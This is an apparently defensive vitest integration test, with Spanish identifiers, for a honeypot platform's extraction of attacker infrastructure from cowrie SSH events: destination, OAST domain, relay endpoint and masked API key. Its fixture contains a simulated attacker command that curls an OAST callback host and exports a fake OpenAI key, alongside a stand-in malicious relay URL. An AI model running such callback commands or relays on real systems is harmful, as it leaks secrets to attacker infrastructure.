// SPDX-License-Identifier: AGPL-3.0-only
/*
 * La infraestructura del atacante (infraestructura-atacante.ts) guardada al
 * recibir, contra una base de verdad (si no hay DATABASE_URL, se salta).
 */
import { randomUUID } from 'node:crypto';
import { readFileSync } from 'node:fs';
import { afterAll, beforeAll, describe, expect, it, vi } from 'vitest';

let hayBase = false;
try {
	for (const l of readFileSync('.env', 'utf8').split('\n')) {
		const m = l.match(/^([A-Z_]+)=(.*)$/);
		if (m && !process.env[m[1]]) process.env[m[1]] = m[2].replace(/^"|"$/g, '');
	}
	hayBase = !!process.env.DATABASE_URL;
} catch {
	hayBase = !!process.env.DATABASE_URL;
}
process.env.CLAVE_SECRETOS ||= '11'.repeat(32);
vi.mock('#lib/server/entorno.ts', () => ({ env: process.env }));
vi.mock('$app/env', () => ({ building: false, dev: true }));
vi.mock('./respuesta/motor', () => ({ alRecibir: vi.fn(async () => {}) }));
vi.mock('./catalogo', async (original) => {
	const catalogo = await original<typeof import('./catalogo')>();
	return {
		...catalogo,
		autorizados: async () => ['cowrie'],
		trampasAutorizadas: async () => catalogo.honeycosas().filter((h) => h.id === 'cowrie')
	};
});
vi.mock('./candado', async (original) => ({
	...(await original<typeof import('./candado')>()),
	coberturaLicencia: async () => () => 'cubierta',
	licenciaGuardada: async () => null
}));

const { db, schema: s } = hayBase ? await import('./db') : ({} as never);
const { recibirEventos } = hayBase ? await import('./sensor') : ({} as never);
const { infraestructuraDe } = hayBase
	? await import('./infraestructura-atacante-db')
	: ({} as never);
const { GENESIS } = await import('@sugardaddy/contrato');
const { eq, like } = await import('drizzle-orm');

vi.setConfig({ testTimeout: 30_000, hookTimeout: 60_000 });

const P = 'zz-infra';
const SENSOR = `${P}-sensor`;
const SSH = `${P}-ssh`;
const A = '203.0.113.81';
const B = '198.51.100.82';
const CLAVE = 'sk-proj-infraestructura-1234567890';

async function entregar(ip: string, detalle: object, prueba = false) {
	const [f] = await db.select().from(s.sensores).where(eq(s.sensores.id, SENSOR));
	const id = randomUUID();
	const l = JSON.stringify({
		version: 2,
		id,
		cuando: new Date().toISOString(),
		trampa: { id: SSH, modulo: 'cowrie', tipo: 'contenedor' },
		sensor: SENSOR,
		origen: { ip },
		accion: 'comando',
		severidad: 'alta',
		conexionEstablecida: true,
		detalle,
		hashAnterior: f.ultimoHash
	});
	await recibirEventos(SENSOR, [l]);
	return id;
}

async function limpiar() {
	await db.delete(s.eventos).where(like(s.eventos.sensor, `${P}%`));
	await db.delete(s.cuarentena).where(like(s.cuarentena.sensor, `${P}%`));
	await db.delete(s.rupturas).where(like(s.rupturas.sensor, `${P}%`));
	await db.delete(s.trampas).where(like(s.trampas.id, `${P}%`));
	await db.delete(s.sensores).where(like(s.sensores.id, `${P}%`));
}

describe.skipIf(!hayBase)('infraestructura del atacante al recibir', () => {
	beforeAll(async () => {
		await limpiar();
		await db.insert(s.sensores).values({
			id: SENSOR,
			nombre: SENSOR,
			claveHash: `x-${SENSOR}`,
			ultimoHash: GENESIS,
			ultimoLatido: new Date()
		});
		await db.insert(s.trampas).values({
			id: SSH,
			nombre: 'Jump host',
			modulo: 'cowrie',
			tipo: 'contenedor',
			donde: 'en la red',
			sensor: SENSOR,
			activo: true,
			ejecutor: 'contenedor@1',
			parametros: {}
		} as typeof s.trampas.$inferInsert);
	});
	afterAll(limpiar);

	it('guarda el destino, el OAST y la clave enmascarada, y los enseña por IP', async () => {
		const id = await entregar(A, {
			eventid: 'cowrie.sugardaddy.joya',
			destino: '198.51.100.7:4444',
			input: `curl -H "x-api-key: y" http://q1.oast.fun; export OPENAI_API_KEY=${CLAVE}`,
			config: JSON.stringify({ openai_api_key: CLAVE, base_url: 'https://relay.malo.example/v1' })
		});
		const filas = await db
			.select()
			.from(s.infraestructuraAtacante)
			.where(eq(s.infraestructuraAtacante.evento, id));
		expect(filas.map((f) => `${f.clase} ${f.host ?? ''}`).sort()).toEqual([
			'credencial ',
			'destino 198.51.100.7',
			'endpoint relay.malo.example',
			'oast q1.oast.fun'
		]);
		expect(JSON.stringify(filas)).not.toContain(CLAVE);
		expect(filas.every((f) => f.ip === A)).toBe(true);
		const vista = await infraestructuraDe({ ip: A });
		expect(vista.find((v) => v.clase === 'endpoint')?.valor).toBe('https://relay.malo.example/v1');
	});

	it('la misma clave desde otra IP se reconoce por su huella', async () => {
		await entregar(B, { config: JSON.stringify({ openai_api_key: CLAVE }) });
		const vista = await infraestructuraDe({ ip: B });
		expect(vista.find((v) => v.clase === 'credencial')?.otrasIps).toBe(1);
	});

	it('se va con su evento', async () => {
		await db.delete(s.eventos).where(like(s.eventos.sensor, `${P}%`));
		expect(await infraestructuraDe({ ip: A })).toEqual([]);
	});
});
